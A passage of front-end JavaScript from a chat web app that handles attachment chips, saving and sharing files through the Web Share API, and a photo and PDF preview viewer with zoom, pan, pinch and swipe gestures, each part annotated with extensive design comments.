    // multi-megabyte original took seconds to arrive when the bubble asked for
    // it for the first time, and there is no reason for that wait to land on
    // the one moment you are watching for a result.
    const src = ATTACH_IMAGE_RE.test(attachment.path || "") ? imageSrc(attachment.path) : null;
    if (src) {
      const thumb = document.createElement("img");
      thumb.className = "attach-thumb";
      thumb.src = src;
      thumb.alt = "";
      // A file that will not render must not leave a broken-image glyph in the
      // composer: drop back to the name, which is still true.
      thumb.onerror = () => thumb.remove();
      chip.appendChild(thumb);
    }
    const label = document.createElement("span");
    label.className = "attach-name";
    label.textContent = shortName(attachment.name);
    chip.appendChild(label);
    chip.title = attachment.name; // the full name is always one hover away
    if (src) {
      chip.classList.add("attach-openable");
      chip.onclick = (event) => {
        if (event.target.closest("button")) return; // ✕ is not "open it"
        const group = attachments
          .filter((a) => ATTACH_IMAGE_RE.test(a.path || ""))
          .map((a) => ({ src: imageSrc(a.path), name: a.name, file: a.path }));
        openPreview(src, attachment.name, group, group.findIndex((g) => g.src === src));
      };
    } else if (isPdfPath(attachment.path)) {
      // The document you are about to send, before you send it — the same tap
      // as a photo's, onto the same viewer. Deliberately WITHOUT a page-one
      // thumbnail: that would rasterise a page for every PDF the composer is
      // holding, and unlike IMG_4021.jpg a document's name usually says which
      // one it is.
      chip.classList.add("attach-openable");
      chip.onclick = (event) => {
        if (event.target.closest("button")) return; // ✕ is not "open it"
        openPdfPreview(attachment.path, attachment.name);
      };
    }
    const remove = document.createElement("button");
    remove.type = "button";
    remove.textContent = "✕";
    remove.onclick = () => {
      const [gone] = attachments.splice(i, 1);
      // Taking a SHARED item out is a dismissal, and the server has to hear it:
      // otherwise the next repaint of the inbox puts it straight back, and the
      // ✕ reads as broken.
      if (gone && gone.share) dropShare(gone.share);
      renderAttachments();
    };
    chip.appendChild(remove);
    box.appendChild(chip);
  });
}

// [ATTACH-SAVE-START]
// Looking at an attachment is not having it. A photo could be pinched and a PDF
// paged through, and there was still no way to get either OFF the chat and into
// Files, Photos or a folder — the one thing you want after reading a document
// somebody sent you.
//
// It saves the FILE, never what is on screen: for a PDF that is the document,
// not the page being read (a long-press on a page would save the page's PNG,
// which is the wrong object and silently so). The bytes are fetched and handed
// to `saveBlob` — the same one function the PDF export already saves through,
// because "put a file on this device" is one behaviour and two of them would
// diverge on the phone first.
function downloadSrc(path) {
  const params = new URLSearchParams({ path });
  if (token) params.set("token", token);
  return `/download?${params}`;
}

async function saveAttachment(path, name) {
  const label = name || String(path).split("/").pop();
  try {
    const response = await fetch(downloadSrc(path));
    if (!response.ok) {
      const body = await response.json().catch(() => ({}));
      showToast(`couldn't save ${label}: ${body.error || response.status}`);
      return false;
    }
    // Named from what the CLIENT knows, not from the response header: the
    // server's ASCII fallback is a transliteration, and the chat already holds
    // the real name — "Zażółć.pdf" must not save as "Za______.pdf".
    saveBlob(await response.blob(), label);
    return true;
  } catch {
    showToast(`couldn't save ${label} — is the server reachable?`);
    return false;
  }
}
// [ATTACH-SAVE-END]

// [ATTACH-SHARE-START]
// Save puts the file in Files. Share hands it to whoever it is FOR — Messages,
// Mail, Photos, AirDrop, another app — which on a phone is what "get this off
// the chat" nearly always means, and doing it through Files is a detour via a
// second app that then has to find the file again. iOS's own sheet does all of
// it in one tap, and the Web Share API can hand that sheet a real File.
//
// Whether the button is drawn at all is PROBED, never assumed: `navigator.share`
// on its own is text-and-URL sharing (every desktop browser has it), and a
// share button that opens a sheet with no file in it is worse than no share
// button. The probe is a dummy File through `canShare`, answered once — the
// answer cannot change within a page.
//
// What is shared is the FILE, never what is on screen — the same object Save
// saves, for the same reason: a PDF shares as the document, not as the PNG of
// page 7.
let shareFilesSupported = null;

function canShareFiles() {
  if (shareFilesSupported === null) {
    try {
      const probe = new File(["aish"], "probe.txt", { type: "text/plain" });
      shareFilesSupported = !!(
        navigator.share && navigator.canShare && navigator.canShare({ files: [probe] })
      );
    } catch {
      shareFilesSupported = false;
    }
  }
  return shareFilesSupported;
}

// The bytes of the file the share sheet is being opened on, kept because the
// sheet may be asked for twice — see the NotAllowedError case below.
let sharePrimed = { path: "", file: null, pending: null };

// Fetch once, keep the File. A rejection is NOT kept: a failed fetch is a
// server that was unreachable a second ago, and a cached rejection would make
// every later tap fail without asking again.
function attachmentFile(path, name) {
  if (sharePrimed.path === path && (sharePrimed.file || sharePrimed.pending)) {
    return sharePrimed.file ? Promise.resolve(sharePrimed.file) : sharePrimed.pending;
  }
  const cell = { path, file: null, pending: null };
  sharePrimed = cell;
  cell.pending = (async () => {
    const response = await fetch(downloadSrc(path));
    if (!response.ok) {
      const body = await response.json().catch(() => ({}));
      throw new Error(String(body.error || response.status));
    }
    const blob = await response.blob();
    // Named and typed for the RECEIVING app: the name is the chat's (the
    // header's is an ASCII transliteration, as [ATTACH-SAVE] explains), and
    // the type decides which apps the sheet even offers.
    const file = new File([blob], name, { type: blob.type || "application/octet-stream" });
    if (sharePrimed === cell) cell.file = file;
    return file;
  })();
  cell.pending.catch(() => {
    if (sharePrimed === cell) sharePrimed = { path: "", file: null, pending: null };
  });
  return cell.pending;
}

// Start the download while the finger is still DOWN. iOS only allows a share
// sheet to open for a tap that is still current, and a multi-megabyte PDF
// arriving over the tunnel outlives that window — so the press begins the
// fetch and the release usually has an already-resolved File to hand over.
// Fire-and-forget on purpose: a failure here is reported by the tap that
// follows, which is the one the owner is watching.
function primeShare(path, name) {
  if (path) attachmentFile(path, name || String(path).split("/").pop()).catch(() => {});
}

async function shareAttachment(path, name) {
  const label = name || String(path).split("/").pop();
  const ready = sharePrimed.path === path && !!sharePrimed.file;
  let file;
  try {
    file = await attachmentFile(path, label);
  } catch (err) {
    showToast(`couldn't share ${label}: ${(err && err.message) || "unreachable"}`);
    return false;
  }
  // Asked again for THIS file: a browser can share files in general and refuse
  // a particular type, and finding that out from an empty sheet is no answer.
  if (!navigator.canShare || !navigator.canShare({ files: [file] })) {
    showToast(`${label} can't be shared — Save puts it in Files`);
    return false;
  }
  try {
    await navigator.share({ files: [file], title: label });
    return true;
  } catch (err) {
    // Dismissing the sheet is a decision, not a failure — it says nothing.
    if (err && err.name === "AbortError") return false;
    // The one tap that had to wait for the bytes can outlive the gesture iOS
    // will open a sheet for. The file is HERE now, so the honest ask is to tap
    // again — the second tap opens the sheet with nothing to wait for.
    const stale = !ready && err && err.name === "NotAllowedError";
    showToast(stale ? `${label} is ready — tap share again` : `couldn't share ${label}`);
    return false;
  }
}
// [ATTACH-SHARE-END]

// [PREVIEW-START]
// Tap a picture, see the picture. It opens from three places — a composer
// attachment chip, an attachment on a sent message, and an inline image the
// model produced — and all three used to do something else or nothing: the
// composer chip was inert, and a thumbnail opened a NEW TAB, which from an
// installed PWA means leaving the app for Safari to look at your own photo.
//
// Deliberately NOT a dismiss-on-tap-the-image overlay: long-press on the image
// is how iOS offers Save Image, and a tap handler there makes that fiddly. The
// backdrop, the ✕ and Escape all close it.
// `group` is the pictures this one belongs to — the images in the same message,
// or the ones waiting in the composer — so a swipe can move between them.
// Opening a lone picture passes nothing and the paging simply never engages.
//
// A PDF opens here too, because its PAGES are the pictures: the group is the
// document's pages, rasterised one at a time by the server, and every gesture
// the viewer already has means the obvious thing on a page — swipe to turn it,
// pinch to read the small print, the counter is the page number. See
// openPdfPreview for why it is not an <iframe>.
let previewGroup = [];
let previewIndex = 0;
// The src currently ON the image, tracked rather than read back: the DOM
// returns an absolutised URL, so comparing against it would never match and
// every repaint would re-set the src — which restarts the load of a page that
// is already on screen.
let previewSrc = "";
// The document the open preview belongs to, "" for photographs. Its page count
// arrives AFTER the preview opens (L7 — a tap opens the picture, it does not
// wait for a round trip), by which time the owner may have closed it or opened
// something else, so a late answer is applied only if it still names what is
// on screen.
let previewDoc = "";
let previewPending = null;

// A page that renders quickly should show no spinner at all: the flash of one
// is more noticeable than the wait it announces.
const PREVIEW_STATUS_MS = 200;

function isPdfPath(path) {
  return /\.pdf$/i.test(String(path == null ? "" : path));
}

function pdfPageSrc(path, page) {
  const params = new URLSearchParams({ path, page: String(page) });
  if (token) params.set("token", token);
  return `/pdf/page?${params}`;
}

// `doc` is the PDF these pictures are pages of, and it is set BEFORE anything
// is shown rather than by the caller afterwards: the first page is the one with
// the longest wait (nothing of that document is rendered yet), so a preview
// that only learns it is a document after painting has already missed the
// moment it needed to say "rendering…".
function openPreview(src, name, group, index, doc) {
  const box = $("preview");
  if (!box) return;
  previewDoc = doc ? String(doc) : "";
  previewGroup = Array.isArray(group) && group.length ? group : [{ src, name }];
  previewIndex = Math.max(0, Math.min(previewGroup.length - 1, index || 0));
  previewShow(previewIndex);
  box.hidden = false;
  // Every picture opens at fit. Inheriting the last one's zoom would show a
  // new photo already halfway into a corner ([PREVIEW-GESTURE]).
  previewReset();
}

// A PDF, previewed as the pages it is made of.
//
// Rejected: an <iframe> pointed at the file. It gives a real PDF viewer on a
// desktop and fails on the device this feature is for — iOS Safari renders
// only the FIRST page of an embedded PDF, and inside a standalone PWA there is
// no browser chrome to escape to. Rejected too: a PDF renderer on the client,
// which is a megabyte of library for something the server already does (aish
// depends on PyMuPDF, and `read_pdf` rasterises a page it cannot read as text
// for exactly the same reason — an unreadable page IS a picture).
//
// Page 1 goes up on the tap, before anything is known about the document. The
// count only decides how far a swipe may go, so waiting for it would make
// opening an attachment the one action in the app that costs a round trip.
function openPdfPreview(path, name) {
  const label = name || String(path).split("/").pop();
  const first = pdfPageSrc(path, 1);
  openPreview(first, label, [{ src: first, name: label, file: path }], 0, path);
  if (!previewIsOpen()) return;
  const params = new URLSearchParams({ path });
  if (token) params.set("token", token);
  fetch(`/pdf/info?${params}`)
    .then((response) => (response.ok ? response.json() : null))
    .then((info) => info && previewAdoptPages(path, label, info.pages))
    // A count that never arrives leaves a one-page document: page 1 is on
    // screen and readable, which is strictly better than an error over a
    // picture the owner can already see.
    .catch(() => {});
}

// The pages, once the server has said how many there are. Guarded on the
// document still being the one open: this lands from a fetch, and the tap that
// closed the preview or opened another file has no way to cancel it.
function previewAdoptPages(path, name, pages) {
  const total = Math.max(1, Math.floor(Number(pages) || 1));
  if (!previewIsOpen() || previewDoc !== String(path) || total < 2) return false;
  previewGroup = Array.from({ length: total }, (_, i) => ({
    src: pdfPageSrc(path, i + 1),
    name,
    file: path, // every page saves the DOCUMENT, not itself
  }));
  previewShow(Math.min(previewIndex, total - 1)); // the counter, under the page already up
  return true;
}

// Put picture `i` on screen. The ONE writer of what the preview is showing —
// the src, the name, the counter, the index and what the status line says all
// move together, and a half-applied step (new picture, old name) is the kind
// of thing nobody notices until they are trying to tell two photos apart.
function previewShow(i) {
  const item = previewGroup[i];
  if (!item) return;
  previewIndex = i;
  if (item.src !== previewSrc) {
    previewSrc = item.src;
    $("preview-img").classList.remove("broken"); // the last one's failure is not this one's
    $("preview-img").src = item.src;
    previewAwaitPage();
  }
  $("preview-img").alt = item.name || "";
  $("preview-name").textContent = item.name || "";
  // Which FILE is behind this picture, and therefore what Save would save. It
  // moves with the picture like everything else here: a save button naming the
  // document you have swiped away from is the same class of half-applied step
  // as a new picture under an old name.
  const save = $("preview-save");
  if (save) {
    save.hidden = !item.file;
    save.title = item.file ? `Save ${item.name || "this file"}${previewSaveHint()}` : "";
  }
  // Share rides along with Save — same file, same moment — but is drawn only
  // where the browser can actually hand a FILE to a share sheet ([ATTACH-SHARE]).
  const share = $("preview-share");
  if (share) {
    share.hidden = !item.file || !canShareFiles();
    share.title = item.file ? `Share ${item.name || "this file"}` : "";
  }
  const counter = $("preview-count");
  if (counter) {
    // Only when there IS a set: "1 / 1" on a single photo is noise that also
    // implies a swipe would do something.
    counter.textContent = previewGroup.length > 1 ? `${i + 1} / ${previewGroup.length}` : "";
    counter.hidden = previewGroup.length < 2;
  }
  previewPrefetch();
}

// What the picture cannot say for itself while it is not there yet. A photo is
// already on the device and needs none of this; a PDF page is RENDERED when it
// is asked for, and a black screen during that reads as a preview that opened
// onto nothing.
function previewStatus(text) {
  const el = $("preview-status");
  if (!el) return;
  el.textContent = text || "";
  el.hidden = !text;
}

function previewAwaitPage() {
  if (previewPending) clearTimeout(previewPending);
  previewStatus("");
  if (!previewDoc) return; // a photo arrives from the device, not from a renderer
  const page = previewIndex + 1;
  previewPending = setTimeout(() => {
    previewPending = null;
    previewStatus(`Rendering page ${page}…`);
  }, PREVIEW_STATUS_MS);
}

function previewPageLoaded() {
  if (previewPending) clearTimeout(previewPending);
  previewPending = null;
  previewStatus("");
  $("preview-img").classList.remove("broken");
}

// The one case where the overlay must speak: the bytes never came. For a page
// that is a rendering that failed (encrypted, corrupt, a page that is not
// there); for a photo it is a file that has gone since it was sent. Either way
// the alternative is a broken-image glyph on black.
function previewPageFailed() {
  if (previewPending) clearTimeout(previewPending);
  previewPending = null;
  previewStatus(
    previewDoc ? `Page ${previewIndex + 1} couldn't be rendered` : "This picture couldn't be loaded"
  );
  // And the failed <img> goes with it. A broken image is not blank: the browser
  // draws its own glyph WITH the alt text — in the corner, over the bar, so the
  // file name appeared twice and the message below read as a third thing on a
  // screen that has nothing on it. Hidden, not emptied, so the gesture layer
  // still measures the same box.
  $("preview-img").classList.add("broken");
}

// The next page and the one before it, fetched while the current one is being
// read. Only for a document: a photo's bytes are already on the device (the
// bubble or the composer chip fetched them), whereas every page is a render
// the server has not been asked for yet, and a swipe that waits for one is a
// swipe that feels broken.
function previewPrefetch() {
  if (!previewDoc || typeof Image !== "function") return;
  for (const step of [1, -1]) {
    const item = previewGroup[previewIndex + step];
    if (item) new Image().src = item.src;
  }
}

function previewGroupState() {
  return { count: previewGroup.length, index: previewIndex };
}

// What Save would save right now, or null when there is nothing behind the
// picture. Read at the moment of the tap rather than captured when the button
// was drawn — a swipe moves the file under it.
function previewSaveTarget() {
  const item = previewGroup[previewIndex];
  return item && item.file ? { file: item.file, name: item.name } : null;
}

// Step to the next/previous picture: the current one slides out the way it was
// pushed, the new one comes in from the other side. Done on the single <img>
// rather than two elements — a viewer that keeps both loaded is a memory
// problem on a phone for a nicety nobody asked for.
//
// A step in flight owns the picture until it lands. The slide is a three-stage
// sequence on one element, and a second step begun inside the first repaints
// the slide from its middle and queues a move to the page already being moved
// to — a finger cannot do that, but a HELD-DOWN arrow key fires every few
// milliseconds and does it a dozen times.
let previewStepping = false;

function previewStep(direction) {
  const box = previewBox();
  const next = previewIndex + direction;
  if (previewStepping || !box || !previewGroup[next]) return false;
  previewStepping = true;
  previewState = { scale: 1, x: -direction * box.view.w, y: 0 };
  previewPaint(true, 0, true);
  setTimeout(() => {
    // Cleared here rather than when the incoming picture finishes animating:
    // that last stage runs in a requestAnimationFrame, which a hidden page
    // never runs at all — a flag left set there would wedge the pager.
    previewStepping = false;
    previewShow(next);
    previewState = { scale: 1, x: direction * box.view.w, y: 0 };
    previewPaint(false, 0, true);      // placed off-screen with no animation…
    requestAnimationFrame(() => {
      previewState = { scale: 1, x: 0, y: 0 };
      previewPaint(true);              // …then animated home
    });
  }, PREVIEW_SLIDE_MS);
  return true;
}

const PREVIEW_SLIDE_MS = 200;

// The keyboard's half of the two gestures a desktop has no fingers for: ← / →
// turn the page a swipe would, and Cmd/Ctrl+S saves what the Save button saves.
//
// While it is up the preview OWNS these keys, because it is the topmost layer —
// it is opened FROM every other one. So an arrow is consumed even at the ends of
// the set, where the swipe merely gives: falling through would turn "there is no
// page 10" into the step screen underneath silently moving a step.
//
// Cmd/Ctrl+S is the exception that must NOT be consumed unconditionally. It maps
// to exactly what the Save button does, and only where that button is drawn — a
// picture with no file behind it has nothing to hand over, and swallowing the
// chord there is a shortcut that silently does nothing, which is
// indistinguishable from one that missed.
function previewKey(e) {
  if (!previewIsOpen() || e.altKey || e.shiftKey) return false;
  if ((e.metaKey || e.ctrlKey) && e.key.toLowerCase() === "s") {
    const target = previewSaveTarget();
    if (!target) return false;
    saveAttachment(target.file, target.name);
    return true;
  }
  if (e.metaKey || e.ctrlKey) return false;
  if (e.key === "ArrowRight" || e.key === "ArrowLeft") {
    previewStep(e.key === "ArrowRight" ? 1 : -1);
    return true;
  }
  return false;
}

// The chord is otherwise invisible: there is nothing on a photograph to say a
// key does anything, and this one is TAKEN from the browser's own Save. Shown
// only on a pointer that has a modifier key beside it — a phone would be
// advertising a chord it cannot type.
function previewSaveHint() {
  if (typeof matchMedia !== "function" || !matchMedia("(pointer: fine)").matches) return "";
  return /Mac|iP(hone|ad|od)/.test(navigator.platform || navigator.userAgent || "")
    ? " (⌘S)"
    : " (Ctrl+S)";
}

function closePreview() {
  const box = $("preview");
  if (!box || box.hidden) return false;
  previewSnapshot(); // before the reset below wipes what /debug would report
  box.hidden = true;
  // Drop the bytes' claim on memory, and make sure a stale picture can never
  // flash when the next one is opened.
  $("preview-img").removeAttribute("src");
  previewSrc = "";
  // The document goes with it, so a page count still in flight cannot land on
  // a preview that has been closed — and so the next photo is not treated as
  // a page that needs rendering.
  previewDoc = "";
  previewPageLoaded(); // clears the pending status timer and the status line
  previewReset();
  return true;
}

function previewIsOpen() {
  const box = $("preview");
  return !!box && !box.hidden;
}
// [PREVIEW-END]

// [PREVIEW-GESTURE-START]
// The gestures every photo viewer has, and which one without them is judged
// against: double-tap to zoom (and again to fit), drag to pan while zoomed,
// pinch to zoom by hand, and — at fit — a drag DOWN that carries the picture
// with your finger and lets go of it.
//
// The transform is modelled as pure functions over {scale, x, y} so the maths
// can be checked without a browser: the interesting failures here are not
// "does it move" but "does it move to the RIGHT place" — a zoom that does not
// keep the tapped detail under the finger, or a pan that lets the picture
// wander off into the black.
//
// Coordinates are relative to the IMG's own box (not the viewport), and the
// origin is its centre, which is where a CSS transform scales from.
const PREVIEW_ZOOM = 2.5;      // what a double-tap goes to; Photos-ish
const PREVIEW_MAX_ZOOM = 6;
const PREVIEW_DISMISS_PX = 100; // drag further than this at fit and it closes
const PREVIEW_TAP_MS = 300;     // two taps inside this are a double-tap
const PREVIEW_TAP_SLOP = 24;    // …and within this distance of each other

// The picture as actually drawn at scale 1. `object-fit: contain` letterboxes
// it, and panning must be bounded by the PICTURE rather than by the element —
// bounding by the element lets you drag the image off into the empty margin,
// which feels broken in a way that is hard to name.
function previewContent(view, natural) {
  if (!natural.w || !natural.h || !view.w || !view.h) return { w: view.w, h: view.h };
  const ratio = natural.w / natural.h;
  const w = Math.min(view.w, view.h * ratio);
  return { w, h: w / ratio };
}

// Keep the picture covering the screen: no offset that would show black where
// the picture could be. Below fit scale there is nothing to pan, so it centres.
function previewClamp(state, view, natural) {
  const content = previewContent(view, natural);
  const maxX = Math.max(0, (content.w * state.scale - view.w) / 2);
  const maxY = Math.max(0, (content.h * state.scale - view.h) / 2);
  return {
    scale: state.scale,
    x: Math.min(maxX, Math.max(-maxX, state.x)),
    y: Math.min(maxY, Math.max(-maxY, state.y)),
  };
}

// Scale about `point`, leaving whatever is under it exactly where it is. This
// is the difference between "zoom" and "zoom to the middle and hunt for the bit
// you wanted": double-tapping a face should enlarge THAT face.
function previewZoomAt(state, scale, point, view, natural) {
  scale = Math.min(PREVIEW_MAX_ZOOM, Math.max(1, scale));
  const k = scale / state.scale;
  return previewClamp({
    scale,
    x: (point.x - view.w / 2) * (1 - k) + state.x * k,
    y: (point.y - view.h / 2) * (1 - k) + state.y * k,
  }, view, natural);
}

// A double-tap toggles: zoomed in anywhere goes back to fit, which is what
// every viewer does and saves a pinch-out to escape.
function previewToggleZoom(state, point, view, natural) {
  const target = state.scale > 1.01 ? 1 : PREVIEW_ZOOM;
  return previewZoomAt(state, target, point, view, natural);
}

// A drag at fit scale is a dismissal in progress: the picture follows the
// finger and the background fades, so it is obvious what letting go will do.
// Once ZOOMED the same drag is a pan instead — a picture you are examining
// must not fall out of the window because you looked at its bottom edge.
function previewDrag(state, delta, view, natural) {
  if (state.scale > 1.01) {
    return {
      ...previewClamp({ scale: state.scale, x: state.x + delta.x, y: state.y + delta.y },
        view, natural),
      dismissing: 0,
    };
  }
  // Only downward carries the picture: sideways at fit does nothing (there is
  // no next photo to page to), and upward is left alone.
  const down = Math.max(0, delta.y);
  return { scale: 1, x: 0, y: down, dismissing: down / PREVIEW_DISMISS_PX };
}

// Paging between the pictures in one message. Horizontal only at FIT — zoomed,
// a sideways drag is a pan, and stealing it to change picture would make a
// close look impossible to examine.
//
// No wrap: the ends resist instead. Wrapping saves a swipe and costs you the
// knowledge of where you are in a set of three, which is the wrong trade for a
// handful of photos.
const PREVIEW_SWIPE_PX = 70;   // past this on release, the picture changes
const PREVIEW_END_DRAG = 0.35; // how much the ends give, so they feel like ends

function previewSwipe(delta, group) {
  const atEnd =
    (delta.x > 0 && group.index === 0) ||
    (delta.x < 0 && group.index >= group.count - 1);
  return { scale: 1, x: atEnd ? delta.x * PREVIEW_END_DRAG : delta.x, y: 0, swiping: true };
}

// Which way to step on release: -1 back, +1 on, 0 stay. A short drag stays,
// and so does one against an end — the rubber-band already said so.
function previewSwipeStep(x, group) {
  if (Math.abs(x) < PREVIEW_SWIPE_PX) return 0;
  if (x < 0 && group.index < group.count - 1) return 1;
  if (x > 0 && group.index > 0) return -1;
  return 0;
}

// Which axis a drag is committed to. Decided once, from the first movement
// worth calling a direction, and then kept: a swipe that re-decides mid-drag
// wobbles between paging and dismissing and does neither cleanly.
function previewAxis(delta) {
  if (Math.hypot(delta.x, delta.y) < 8) return null;
  return Math.abs(delta.x) > Math.abs(delta.y) ? "x" : "y";
}

function previewDragEnds(state) {
  return state.scale <= 1.01 && state.y >= PREVIEW_DISMISS_PX;
}

// Two fingers do TWO things at once, and both have to be honoured: they scale
// by how far apart they have moved, and they carry the picture by how far the
// pair as a whole has travelled. `from` is the midpoint where the pinch began,
// `to` is where it is now.
//
// The bit of picture under the fingers when they landed stays under them: find
// its content coordinate against the state at the START of the pinch, then put
// that coordinate under the CURRENT midpoint. A pure two-finger drag (ratio 1)
// therefore moves the picture exactly with the fingers.
//
// Anchoring on `to` alone — as this did — gives a REVERSED two-finger pan. The
// correction (to - centre)(1 - scale ratio) is negative once you are zooming
// in, so the picture slides the opposite way to the hands moving it, which is
// unmistakable to use and entirely invisible in a symmetric pinch test where
// the midpoint never moves.
function previewPinch(startState, ratio, from, to, view, natural) {
  const scale = Math.min(PREVIEW_MAX_ZOOM, Math.max(1, startState.scale * ratio));
  // The content coordinate under the fingers when they landed (unscaled,
  // relative to the centre, which is what the transform scales about).
  const anchor = {
    x: (from.x - view.w / 2 - startState.x) / startState.scale,
    y: (from.y - view.h / 2 - startState.y) / startState.scale,
  };
  return previewClamp({
    scale,
    x: to.x - view.w / 2 - scale * anchor.x,
    y: to.y - view.h / 2 - scale * anchor.y,
  }, view, natural);
}
// [PREVIEW-GESTURE-END]

// The DOM half of the preview gestures. Everything above is arithmetic; this
// is the part that has to know about fingers. Pointer events rather than touch
// events so a mouse gets the same behaviour for free (double-CLICK to zoom,
// drag to pan, wheel to scale) — and so two fingers are just two pointer ids
// instead of a second event family.
let previewState = { scale: 1, x: 0, y: 0 };
const previewPointers = new Map();
let previewDragFrom = null;   // {x, y, state, moved} while one finger is down
let previewPinchFrom = null;  // {dist, state} while two are
let previewLastTap = 0;
let previewLastTapAt = { x: 0, y: 0 };

// The element's LAYOUT box, in viewport coordinates — deliberately NOT
// getBoundingClientRect(), which reports the box AFTER the transform. Reading
// it there is the bug that let the picture escape: every clamp was measured
// against a "screen" that grew with the zoom, so at 6x the bounds were six
// times too generous and the photo could be flung right off, leaving a screen
// of black. It cannot be caught by the transform tests — they are handed a
// correct view — and it looks perfectly reasonable in the source.
//
// #preview is `position: fixed` and untransformed, so it is both a trustworthy
// origin and the image's offsetParent.
function previewBox() {
  const el = $("preview-img");
  const outerEl = $("preview");
  if (!el || !outerEl || !outerEl.getBoundingClientRect) return null;
  const outer = outerEl.getBoundingClientRect();
  const width = el.offsetWidth || outer.width;
  const height = el.offsetHeight || outer.height;
  return {
    view: { w: width, h: height },
    natural: { w: el.naturalWidth || 0, h: el.naturalHeight || 0 },
    rect: {
      left: outer.left + (el.offsetLeft || 0),
      top: outer.top + (el.offsetTop || 0),
      width,
      height,
    },
  };
}

function previewReset() {
  previewState = { scale: 1, x: 0, y: 0 };
  previewPointers.clear();
  previewDragFrom = previewPinchFrom = null;
  previewPaint(false);
}

// The one writer of what the preview looks like. `settle` animates — used when
// letting go, never while a finger is down, where the picture must track it
// exactly or the whole thing feels like it is lagging.
function previewPaint(settle, dismissing = 0, free = false) {
  const el = $("preview-img");
  const box = $("preview");
  if (!el || !box) return;
  // THE enforcement point. Every gesture path already clamps its own result,
  // and that was not enough: it makes "the picture stays on screen" a property
  // of five call sites agreeing, so one new path — or one that runs before the
  // image has loaded and knows its shape — puts the photo somewhere it cannot
  // be recovered from. Clamping HERE makes an out-of-bounds transform
  // unwritable rather than merely unwritten.
  //
  // The dismissal drag is the one deliberate exception: it is *supposed* to
  // carry the picture off the bottom of the screen.
  if (!dismissing && !free) {
    const measured = previewBox();
    if (measured) previewState = previewClamp(previewState, measured.view, measured.natural);
  }
  if (el.classList) el.classList.toggle("settling", !!settle);
  if (el.style) {
    el.style.transform =
      `translate(${previewState.x}px, ${previewState.y}px) scale(${previewState.scale})`;
    // Fading the surround as it is dragged away is what says "let go and this
    // closes" without a word of instruction.
    el.style.opacity = String(Math.max(0.3, 1 - dismissing * 0.6));
  }
  if (box.style) box.style.background = `rgba(0, 0, 0, ${Math.max(0.35, 1 - dismissing * 0.7)})`;
}

function previewPoint(event, rect) {
  return { x: event.clientX - rect.left, y: event.clientY - rect.top };
}

function previewDown(event) {
  if (event.target.closest && event.target.closest("#preview-bar")) return; // the ✕
  const box = previewBox();
  if (!box) return;
  previewPointers.set(event.pointerId, { x: event.clientX, y: event.clientY });
  // Deliberately NO setPointerCapture. Capturing on the <img> looked like the
  // careful thing to do and silently broke every drag: the capture was lost a
  // frame later (a transformed capture target), the lostpointercapture came
  // with a pointercancel, and that ended the gesture — so exactly ONE move was
  // ever applied and a 220px drag registered as 18px. The overlay is
  // full-screen and the listeners are on it, so the pointer has nowhere to
  // escape to and capture buys nothing.
  if (previewPointers.size === 2) {
    const [a, b] = [...previewPointers.values()];
    previewPinchFrom = {
      dist: Math.hypot(a.x - b.x, a.y - b.y) || 1,
      state: previewState,
      // Where the pair began, so the picture can follow them as they travel.
      mid: {
        x: (a.x + b.x) / 2 - box.rect.left,
        y: (a.y + b.y) / 2 - box.rect.top,
      },
    };
    previewDragFrom = null;
    return;
  }
  previewDragFrom = { x: event.clientX, y: event.clientY, state: previewState, moved: false };
}

function previewMove(event) {
  const box = previewBox();
  if (!box || !previewPointers.has(event.pointerId)) return;
  previewPointers.set(event.pointerId, { x: event.clientX, y: event.clientY });
  event.preventDefault();

  if (previewPointers.size >= 2 && previewPinchFrom) {
    const [a, b] = [...previewPointers.values()];
    const dist = Math.hypot(a.x - b.x, a.y - b.y) || 1;
    const mid = { x: (a.x + b.x) / 2 - box.rect.left, y: (a.y + b.y) / 2 - box.rect.top };
    previewState = previewPinch(
      previewPinchFrom.state, dist / previewPinchFrom.dist,
      previewPinchFrom.mid, mid, box.view, box.natural,
    );
    previewPaint(false);
    return;
  }
  if (!previewDragFrom) return;
  const delta = { x: event.clientX - previewDragFrom.x, y: event.clientY - previewDragFrom.y };
  if (Math.hypot(delta.x, delta.y) > 6) previewDragFrom.moved = true;
  // At FIT with a set to move through, a sideways drag pages instead of
  // dismissing. The axis is committed once ([PREVIEW-GESTURE]).
  previewDragFrom.axis = previewDragFrom.axis || previewAxis(delta);
  const paging =
    previewDragFrom.state.scale <= 1.01 &&
    previewGroup.length > 1 &&
    previewDragFrom.axis === "x";
  if (paging) {
    const swipe = previewSwipe(delta, previewGroupState());
    previewState = { scale: 1, x: swipe.x, y: 0 };
    previewDragFrom.paging = true;
    previewPaint(false, 0, true);
    return;
  }
  const next = previewDrag(
    { ...previewDragFrom.state, x: previewDragFrom.state.x, y: previewDragFrom.state.y },
    delta, box.view, box.natural,
  );
  previewState = { scale: next.scale, x: next.x, y: next.y };
  previewPaint(false, next.dismissing || 0);
}

function previewUp(event) {
  const box = previewBox();
  previewPointers.delete(event.pointerId);
  if (previewPointers.size < 2) previewPinchFrom = null;
  if (!box || !previewDragFrom) return;
  const drag = previewDragFrom;
  previewDragFrom = null;
  if (previewPointers.size) return; // still pinching with the other finger

  if (drag.moved) {
    previewSnapshot();
    if (drag.paging) {
      const step = previewSwipeStep(previewState.x, previewGroupState());
      // Not far enough, or against an end: the picture goes back, which is the
      // answer to "was that a swipe?" — visibly, it was not.
      if (!step || !previewStep(step)) {
        previewState = { scale: 1, x: 0, y: 0 };
        previewPaint(true);
      }
      return;
    }
    if (previewDragEnds(previewState)) { closePreview(); return; }
    // Not far enough: the picture goes back where it was, which is the answer
    // to "did that do anything?" — it visibly did not.
    previewState = previewClamp(previewState, box.view, box.natural);
    if (previewState.scale <= 1.01) previewState = { scale: 1, x: 0, y: 0 };
    previewPaint(true);
    return;
  }

  // A tap. Two in quick succession, close together, toggle the zoom.
  const now = Date.now();
  const near = Math.hypot(event.clientX - previewLastTapAt.x, event.clientY - previewLastTapAt.y);
  if (now - previewLastTap < PREVIEW_TAP_MS && near < PREVIEW_TAP_SLOP) {
    previewLastTap = 0;
    previewState = previewToggleZoom(
      previewState, previewPoint(event, box.rect), box.view, box.natural,
    );
    previewPaint(true);
    return;
  }
  previewLastTap = now;
  previewLastTapAt = { x: event.clientX, y: event.clientY };
  // A single tap on the SURROUND closes; on the picture it does nothing, so
  // long-press there still offers Save Image ([PREVIEW]). A tap on a BUTTON in
  // the bar is neither: the button's own onclick has run, and closing on top of
  // it would tear the viewer down the moment you asked it to save something.
  if (
    event.target &&
    event.target.id !== "preview-img" &&
    !(event.target.closest && event.target.closest("button")) &&
    previewState.scale <= 1.01
  ) {
